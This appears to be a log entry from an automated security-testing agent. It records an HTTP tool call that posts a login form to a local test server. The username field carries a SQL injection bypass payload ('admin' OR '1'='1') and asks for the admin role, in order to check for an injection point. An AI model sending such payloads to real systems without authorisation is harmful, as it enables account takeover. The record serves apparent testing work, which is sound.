# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 期望响应体大小或内容与基线不同，确认是否存在注入点","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"username=admin' OR '1'='1\u0026password=anything\u0026role=admin","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"},"identifier":"admin_login_sqli_test"}
```

